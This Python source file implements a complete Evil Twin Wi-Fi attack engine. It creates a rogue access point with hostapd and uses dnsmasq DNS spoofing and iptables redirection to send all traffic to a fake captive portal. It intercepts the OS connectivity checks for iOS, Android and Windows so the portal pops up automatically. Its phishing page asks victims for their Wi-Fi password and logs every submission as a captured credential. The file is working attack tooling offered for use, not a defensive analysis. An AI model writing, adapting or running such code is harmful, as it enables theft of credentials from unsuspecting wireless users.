#!/usr/bin/env python3
"""
WDGWatch SCR Terminal - Evil Twin / Captive Portal Engine
Creates a rogue AP (hostapd) + DHCP (dnsmasq) + HTTP credential harvester.
Portal HTML is loaded from disk (static/portals/) — fully customizable.
Requires: sudo, hostapd, dnsmasq, iptables
Install:  sudo apt install hostapd dnsmasq iptables
"""

import os
import subprocess
import threading
import time
import glob
import json
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import parse_qs, urlparse

# ─────────────────────────────────────────────────────────────────────────────
# Portal Template Manager
# ─────────────────────────────────────────────────────────────────────────────

PORTALS_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "static", "portals")
os.makedirs(PORTALS_DIR, exist_ok=True)

_active_portal_file = None  # None = use built-in fallback

SUCCESS_HTML = """<!DOCTYPE html>
<html><head><meta charset="UTF-8"><title>Connecting...</title>
<meta http-equiv="refresh" content="3;url=http://google.com">
<style>
body{display:flex;align-items:center;justify-content:center;min-height:100vh;
     background:#0f2027;color:#fff;font-family:sans-serif;text-align:center;}
.box{padding:40px;}
.icon{font-size:4rem;margin-bottom:16px;}
h2{font-size:1.5rem;margin-bottom:8px;}
p{color:#aaa;font-size:0.9rem;}
</style></head>
<body><div class="box">
<div class="icon">✅</div>
<h2>Connection Established!</h2>
<p>Redirecting internet access...</p>
</div></body></html>"""

_BUILTIN_PORTAL = """<!DOCTYPE html>
<html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Wi-Fi Security Verification</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0;}}
body{{background:linear-gradient(135deg,#0f2027,#203a43,#2c5364);min-height:100vh;
display:flex;align-items:center;justify-content:center;font-family:sans-serif;}}
.card{{background:rgba(255,255,255,0.97);border-radius:16px;padding:40px 36px;
width:100%;max-width:400px;box-shadow:0 20px 60px rgba(0,0,0,0.5);}}
.logo{{text-align:center;margin-bottom:24px;}}
.logo-icon{{font-size:3rem;}}
h2{{text-align:center;color:#1a1a2e;margin-bottom:6px;font-size:1.4rem;}}
p{{text-align:center;color:#666;margin-bottom:24px;font-size:0.9rem;}}
.ssid-box{{background:#f0f4ff;border:1px solid #c8d8ff;border-radius:8px;
padding:10px 16px;margin-bottom:20px;text-align:center;font-weight:bold;
color:#3b5bdb;font-size:1rem;}}
input{{width:100%;padding:14px 16px;border:1.5px solid #ddd;border-radius:10px;
font-size:1rem;margin-bottom:14px;outline:none;}}
button{{width:100%;padding:15px;background:#3b5bdb;color:#fff;border:none;
border-radius:10px;font-size:1rem;font-weight:bold;cursor:pointer;}}
.footer{{margin-top:20px;text-align:center;font-size:0.78rem;color:#aaa;}}
</style></head>
<body><div class="card">
<div class="logo"><div class="logo-icon">📶</div></div>
<h2>Network Security Verification</h2>
<p>Please enter your Wi-Fi password to maintain your connection.</p>
<div class="ssid-box">🔒 {{SSID}}</div>
<form method="POST" action="/login">
<input type="text" name="username" placeholder="Username / Email" autocomplete="off">
<input type="password" name="password" placeholder="Wi-Fi Password" autocomplete="off">
<button type="submit">Connect →</button>
</form>
<div class="footer">Router authentication required.</div>
</div></body></html>"""

def list_portal_templates() -> list:
    """Returns all .html files in the portals directory."""
    files = []
    for path in sorted(glob.glob(os.path.join(PORTALS_DIR, "*.html"))):
        name = os.path.basename(path)
        size = os.path.getsize(path)
        files.append({
            "name":     name,
            "path":     path,
            "size_kb":  round(size / 1024, 1),
            "active":   (_active_portal_file == path)
        })
    return files

def set_active_portal(filename: str) -> dict:
    """Sets the active portal template by filename."""
    global _active_portal_file
    path = os.path.join(PORTALS_DIR, os.path.basename(filename))
    if not os.path.exists(path):
        return {"status": "error", "msg": f"{filename} not found in portals directory"}
    _active_portal_file = path
    return {"status": "ok", "active": filename}

def save_portal_file(filename: str, content: str) -> dict:
    """Saves an HTML file to the portals directory."""
    global _active_portal_file
    safe_name = os.path.basename(filename)
    if not safe_name.endswith(".html"):
        safe_name += ".html"
    path = os.path.join(PORTALS_DIR, safe_name)
    try:
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
        _active_portal_file = path
        return {"status": "saved", "file": safe_name, "active": True}
    except Exception as e:
        return {"status": "error", "msg": str(e)}

def delete_portal_file(filename: str) -> dict:
    global _active_portal_file
    path = os.path.join(PORTALS_DIR, os.path.basename(filename))
    try:
        os.remove(path)
        if _active_portal_file == path:
            _active_portal_file = None
        return {"status": "deleted", "file": filename}
    except Exception as e:
        return {"status": "error", "msg": str(e)}

def _get_portal_html(ssid: str) -> str:
    """Loads active portal template from disk, substituting {{SSID}} placeholder."""
    html = ""
    if _active_portal_file and os.path.exists(_active_portal_file):
        try:
            with open(_active_portal_file, "r", encoding="utf-8") as f:
                html = f.read()
        except Exception:
            pass
    if not html:
        html = _BUILTIN_PORTAL
    return html.replace("{{SSID}}", ssid)

# ─────────────────────────────────────────────────────────────────────────────
# State
# ─────────────────────────────────────────────────────────────────────────────
_state = {
    "active":        False,
    "ssid":          "",
    "channel":       6,
    "iface":         "",
    "credentials":   [],   # list of {"user":..,"pass":..,"ip":..,"time":..}
    "clients":       [],
    "last_error":    "",
    "portal_port":   8888
}

_processes = {
    "hostapd": None,
    "dnsmasq": None,
    "portal":  None
}
_portal_thread = None

HOSTAPD_CONF = "/tmp/scr_hostapd.conf"
DNSMASQ_CONF = "/tmp/scr_dnsmasq.conf"

# ─────────────────────────────────────────────────────────────────────────────
# Config Writers
# ─────────────────────────────────────────────────────────────────────────────

def _write_hostapd_conf(ssid: str, iface: str, channel: int):
    conf = f"""interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
"""
    with open(HOSTAPD_CONF, "w") as f:
        f.write(conf)

def _write_dnsmasq_conf(iface: str):
    conf = f"""interface={iface}
listen-address=192.168.4.1
bind-interfaces
except-interface=lo
dhcp-range=192.168.4.2,192.168.4.50,255.255.255.0,12h
dhcp-option=3,192.168.4.1
dhcp-option=6,192.168.4.1
no-resolv
no-poll
no-hosts
address=/#/192.168.4.1
log-dhcp
"""
    with open(DNSMASQ_CONF, "w") as f:
        f.write(conf)

# ─────────────────────────────────────────────────────────────────────────────
# Captive Portal HTTP Server
# ─────────────────────────────────────────────────────────────────────────────

# ─────────────────────────────────────────────────────────────────────────────
# Captive Portal HTTP Server
# ─────────────────────────────────────────────────────────────────────────────

# OS captive portal detection endpoints:
# Each OS sends HTTP GET to these URLs and expects a specific response.
# By returning something unexpected (302 redirect), the OS shows
# the "Sign in to network" / "Captive Portal" dialog automatically.
_CAPTIVE_DETECT_HOSTS = {
    # Apple iOS / macOS
    "captive.apple.com",
    "www.apple.com",
    "apple.com",
    "appleiphonecel.com.edgekey.net",
    # Android / Google Chrome
    "clients3.google.com",
    "connectivitycheck.gstatic.com",
    "connectivitycheck.android.com",
    "connectivitycheck.google.com",
    # Windows / Microsoft
    "www.msftconnecttest.com",
    "www.msftncsi.com",
    "msftconnecttest.com",
    "msftncsi.com",
    # Linux (Ubuntu, GNOME, Firefox)
    "connectivity-check.ubuntu.com",
    "nmcheck.gnome.org",
    "detectportal.firefox.com",
    "network-test.debian.org",
}

_CAPTIVE_DETECT_PATHS = {
    "/generate_204",          # Android 204 check
    "/hotspot-detect.html",   # Apple iOS check
    "/library/test/success.html",  # Apple macOS check
    "/ncsi.txt",              # Windows NCSI check
    "/connecttest.txt",       # Windows 10/11 check
    "/check_ip",              # GNOME NetworkManager
    "/success.txt",           # Firefox
    "/canonical.html",        # Ubuntu
    "/",                      # Generic fallback check
}

PORTAL_REDIRECT_URL = "http://192.168.4.1:8888/portal"

class PortalHandler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass  # silent

    def _host(self) -> str:
        return self.headers.get("Host", "").split(":")[0].lower().strip()

    def _path(self) -> str:
        return self.path.split("?")[0].rstrip("/") or "/"

    def do_GET(self):
        host = self._host()
        path = self._path()

        # ── Serve the actual portal page
        if path == "/portal" or host == "192.168.4.1":
            html = _get_portal_html(_state["ssid"])
            self._respond(200, html)
            return

        # ── Captive portal detection intercept
        # Return 302 redirect instead of the expected response.
        # This is what triggers the OS's built-in "Sign in to network" notification.
        if host in _CAPTIVE_DETECT_HOSTS or path in _CAPTIVE_DETECT_PATHS:
            # Android generate_204 expects empty 204 — return 302 to trigger notification
            # Apple expects "<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>"
            # Windows expects "Microsoft Connect Test" — return 302 to trigger browser popup
            self._redirect(PORTAL_REDIRECT_URL)
            return

        # ── Any other HTTP request → redirect to portal
        self._redirect(PORTAL_REDIRECT_URL)

    def do_POST(self):
        if self._path() == "/login":
            n = int(self.headers.get("Content-Length", 0))
            raw = self.rfile.read(n).decode(errors="replace")
            params = parse_qs(raw)
            user = params.get("username", [""])[0]
            pwd  = params.get("password", [""])[0]
            ip   = self.client_address[0]
            cred = {
                "username": user,
                "password": pwd,
                "ip":       ip,
                "time":     time.strftime("%H:%M:%S")
            }
            _state["credentials"].append(cred)
            print(f"[EVIL TWIN] CREDENTIAL CAPTURED: {cred}")
            self._respond(200, SUCCESS_HTML)
        else:
            self._redirect(PORTAL_REDIRECT_URL)

    def _redirect(self, url: str):
        body = f'<html><head><meta http-equiv="refresh" content="0;url={url}"></head><body><a href="{url}">Click here</a></body></html>'
        self.send_response(302)
        self.send_header("Location", url)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body.encode())))
        self.send_header("Cache-Control", "no-cache, no-store, must-revalidate")
        self.end_headers()
        self.wfile.write(body.encode())

    def _respond(self, code, body, location=None):
        self.send_response(code)
        if location:
            self.send_header("Location", location)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body.encode())))
        self.send_header("Cache-Control", "no-cache, no-store, must-revalidate")
        self.end_headers()
        self.wfile.write(body.encode())

# ─────────────────────────────────────────────────────────────────────────────
# Engine Control
# ─────────────────────────────────────────────────────────────────────────────

def _setup_interface(iface: str):
    """Sets up the AP interface: fully detach from NM, flush ALL IPs, assign static IP."""
    try:
        # 1. Disconnect from any current connection & unmanage
        subprocess.run(["sudo", "nmcli", "device", "disconnect", iface],
                       capture_output=True, timeout=5)
        subprocess.run(["sudo", "nmcli", "device", "set", iface, "managed", "no"],
                       capture_output=True, timeout=5)
        time.sleep(1.0)   # give NM time to release the interface

        # 2. Down → flush ALL addresses (including any NM-assigned ones) → up
        subprocess.run(["sudo", "ip", "link", "set",   iface, "down"],  capture_output=True)
        subprocess.run(["sudo", "ip", "addr", "flush", "dev", iface],   capture_output=True)
        time.sleep(0.3)
        subprocess.run(["sudo", "ip", "link", "set",   iface, "up"],    capture_output=True)
        time.sleep(0.5)

        # 3. Assign ONLY our gateway IP
        subprocess.run(["sudo", "ip", "addr", "add", "192.168.4.1/24", "dev", iface],
                       capture_output=True)
        time.sleep(0.3)

        # 4. Verify only one IP is assigned
        r = subprocess.run(["ip", "addr", "show", iface], capture_output=True, text=True)
        if "192.168.4.1" not in r.stdout:
            _state["last_error"] = f"IP assignment failed for {iface}"
            return False
        return True
    except Exception as e:
        _state["last_error"] = str(e)
        return False

def _kill_conflicting_services(iface: str):
    """Kill any process that would conflict with hostapd/dnsmasq on this interface."""
    # Kill lingering dnsmasq instances (system service may hold port 53)
    subprocess.run(["sudo", "pkill", "-f", f"dnsmasq.*{iface}"],   capture_output=True)
    subprocess.run(["sudo", "pkill", "-f", "dnsmasq.*scr_dnsmasq"], capture_output=True)
    # Stop systemd-resolved if it holds port 53
    subprocess.run(["sudo", "systemctl", "stop", "systemd-resolved"],
                   capture_output=True, timeout=5)
    time.sleep(0.5)

def _setup_nat(iface_ap: str, iface_internet: str):
    """Enables IP forwarding and NAT. Redirects HTTP/HTTPS to captive portal."""
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("1")
        port = str(_state["portal_port"])

        # ── INPUT rules: allow DHCP + DNS + portal to reach THIS machine ──
        # Without these, a DROP default INPUT policy would silently kill DHCP
        subprocess.run(["sudo", "iptables", "-A", "INPUT", "-i", iface_ap,
                        "-p", "udp", "--dport", "67", "-j", "ACCEPT"],  capture_output=True)  # DHCP server
        subprocess.run(["sudo", "iptables", "-A", "INPUT", "-i", iface_ap,
                        "-p", "udp", "--dport", "53", "-j", "ACCEPT"],  capture_output=True)  # DNS
        subprocess.run(["sudo", "iptables", "-A", "INPUT", "-i", iface_ap,
                        "-p", "tcp", "--dport", "53", "-j", "ACCEPT"],  capture_output=True)  # DNS TCP
        subprocess.run(["sudo", "iptables", "-A", "INPUT", "-i", iface_ap,
                        "-p", "tcp", "--dport", port, "-j", "ACCEPT"], capture_output=True)  # Portal
        subprocess.run(["sudo", "iptables", "-A", "INPUT", "-i", iface_ap,
                        "-p", "tcp", "--dport", "80",  "-j", "ACCEPT"], capture_output=True)  # HTTP

        # ── NAT + FORWARD ────────────────────────────────────────────────
        subprocess.run(["sudo", "iptables", "-t", "nat", "-A", "POSTROUTING",
                        "-o", iface_internet, "-j", "MASQUERADE"], capture_output=True)
        subprocess.run(["sudo", "iptables", "-A", "FORWARD", "-i", iface_ap,
                        "-o", iface_internet, "-j", "ACCEPT"],     capture_output=True)
        subprocess.run(["sudo", "iptables", "-t", "nat", "-A", "PREROUTING",
                        "-i", iface_ap, "-p", "tcp", "--dport", "80",
                        "-j", "DNAT", "--to-destination",
                        f"192.168.4.1:{port}"],                     capture_output=True)
        subprocess.run(["sudo", "iptables", "-t", "nat", "-A", "PREROUTING",
                        "-i", iface_ap, "-p", "tcp", "--dport", "443",
                        "-j", "DNAT", "--to-destination",
                        f"192.168.4.1:{port}"],                     capture_output=True)
    except Exception as e:
        _state["last_error"] += f" NAT: {e}"

def _teardown_nat(iface_ap: str, iface_internet: str):
    try:
        port = str(_state["portal_port"])
        # Remove INPUT rules
        for proto, dport in [("udp","67"),("udp","53"),("tcp","53"),("tcp",port),("tcp","80")]:
            subprocess.run(["sudo", "iptables", "-D", "INPUT", "-i", iface_ap,
                            "-p", proto, "--dport", dport, "-j", "ACCEPT"],
                           capture_output=True)
        # Remove NAT + FORWARD rules
        subprocess.run(["sudo", "iptables", "-t", "nat", "-D", "POSTROUTING",
                        "-o", iface_internet, "-j", "MASQUERADE"], capture_output=True)
        subprocess.run(["sudo", "iptables", "-t", "nat", "-D", "PREROUTING",
                        "-i", iface_ap, "-p", "tcp", "--dport", "80",
                        "-j", "DNAT", "--to-destination",
                        f"192.168.4.1:{port}"],                    capture_output=True)
        subprocess.run(["sudo", "iptables", "-t", "nat", "-D", "PREROUTING",
                        "-i", iface_ap, "-p", "tcp", "--dport", "443",
                        "-j", "DNAT", "--to-destination",
                        f"192.168.4.1:{port}"],                    capture_output=True)
        subprocess.run(["sudo", "iptables", "-D", "FORWARD", "-i", iface_ap,
                        "-o", iface_internet, "-j", "ACCEPT"],     capture_output=True)
    except Exception:
        pass

def _portal_server_thread():
    """Binds on 0.0.0.0 so it serves both at 192.168.4.1 and localhost."""
    try:
        srv = HTTPServer(("0.0.0.0", _state["portal_port"]), PortalHandler)
        srv.timeout = 1
        while _state["active"]:
            srv.handle_request()
        srv.server_close()
    except Exception as e:
        _state["last_error"] = f"Portal server: {e}"

def start_evil_twin(ssid: str, channel: int = 6, iface: str = "wlan1",
                    iface_internet: str = "wlan0") -> dict:
    """
    Starts Evil Twin AP with captive portal credential harvester.
    iface          : AP interface (AP-capable, usually second card)
    iface_internet : existing internet-facing interface for NAT
    """
    global _portal_thread
    if _state["active"]:
        return {"status": "error", "msg": "Already active. Stop first."}

    _state["ssid"]        = ssid
    _state["channel"]     = channel
    _state["iface"]       = iface
    _state["credentials"] = []
    _state["last_error"]  = ""
    _state["active"]      = True

    # ── Prep ──────────────────────────────────────────────────────────────────
    _write_hostapd_conf(ssid, iface, channel)
    _write_dnsmasq_conf(iface)
    _kill_conflicting_services(iface)   # clear the way
    ok = _setup_interface(iface)
    if not ok:
        _state["active"] = False
        return {"status": "error", "msg": f"Interface setup failed: {_state['last_error']}"}

    _setup_nat(iface, iface_internet)

    # ── hostapd ───────────────────────────────────────────────────────────────
    try:
        _processes["hostapd"] = subprocess.Popen(
            ["sudo", "hostapd", HOSTAPD_CONF],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT
        )
        # Give hostapd 2 seconds to start and verify it didn't immediately die
        time.sleep(2)
        if _processes["hostapd"].poll() is not None:
            out, _ = _processes["hostapd"].communicate()
            err_msg = out.decode(errors="replace")[:300] if out else "hostapd exited immediately"
            _state["last_error"] = err_msg
            _state["active"] = False
            return {"status": "error", "msg": f"hostapd failed: {err_msg}"}
    except FileNotFoundError:
        _state["last_error"] = "hostapd not found. Run: sudo apt install hostapd"
        _state["active"] = False
        return {"status": "error", "msg": _state["last_error"]}

    # ── dnsmasq ───────────────────────────────────────────────────────────────
    try:
        _processes["dnsmasq"] = subprocess.Popen(
            ["sudo", "dnsmasq", "-C", DNSMASQ_CONF, "--no-daemon"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT
        )
        time.sleep(0.8)
        if _processes["dnsmasq"].poll() is not None:
            out, _ = _processes["dnsmasq"].communicate()
            err_msg = out.decode(errors="replace")[:200] if out else "dnsmasq exited immediately"
            _state["last_error"] += f" | dnsmasq: {err_msg}"
            # dnsmasq failure is non-fatal — AP may still work
    except FileNotFoundError:
        _state["last_error"] += " | dnsmasq not found. Run: sudo apt install dnsmasq"

    # ── Captive portal HTTP server ────────────────────────────────────────────
    _portal_thread = threading.Thread(target=_portal_server_thread, daemon=True)
    _portal_thread.start()

    return {
        "status":  "active",
        "ssid":    ssid,
        "channel": channel,
        "iface":   iface,
        "portal":  f"http://192.168.4.1:{_state['portal_port']}",
        "warning": _state["last_error"] or None
    }

def stop_evil_twin(iface_internet: str = "wlan0") -> dict:
    _state["active"] = False
    for name, proc in _processes.items():
        if proc:
            try:
                proc.terminate()
                proc.wait(timeout=3)
            except Exception:
                try: proc.kill()
                except Exception: pass
            _processes[name] = None

    _teardown_nat(_state["iface"], iface_internet)

    # Re-enable systemd-resolved
    subprocess.run(["sudo", "systemctl", "start", "systemd-resolved"],
                   capture_output=True, timeout=5)

    # Return interface back to NetworkManager
    iface = _state.get("iface", "wlan1")
    subprocess.run(["sudo", "nmcli", "device", "set", iface, "managed", "yes"],
                   capture_output=True, timeout=5)

    return {"status": "stopped", "credentials_captured": len(_state["credentials"])}

# ─────────────────────────────────────────────────────────────────────────────
# Getters
# ─────────────────────────────────────────────────────────────────────────────
def is_active():          return _state["active"]
def get_credentials():    return _state["credentials"]
def get_state():          return _state
def has_new_cred():       return len(_state["credentials"]) > 0

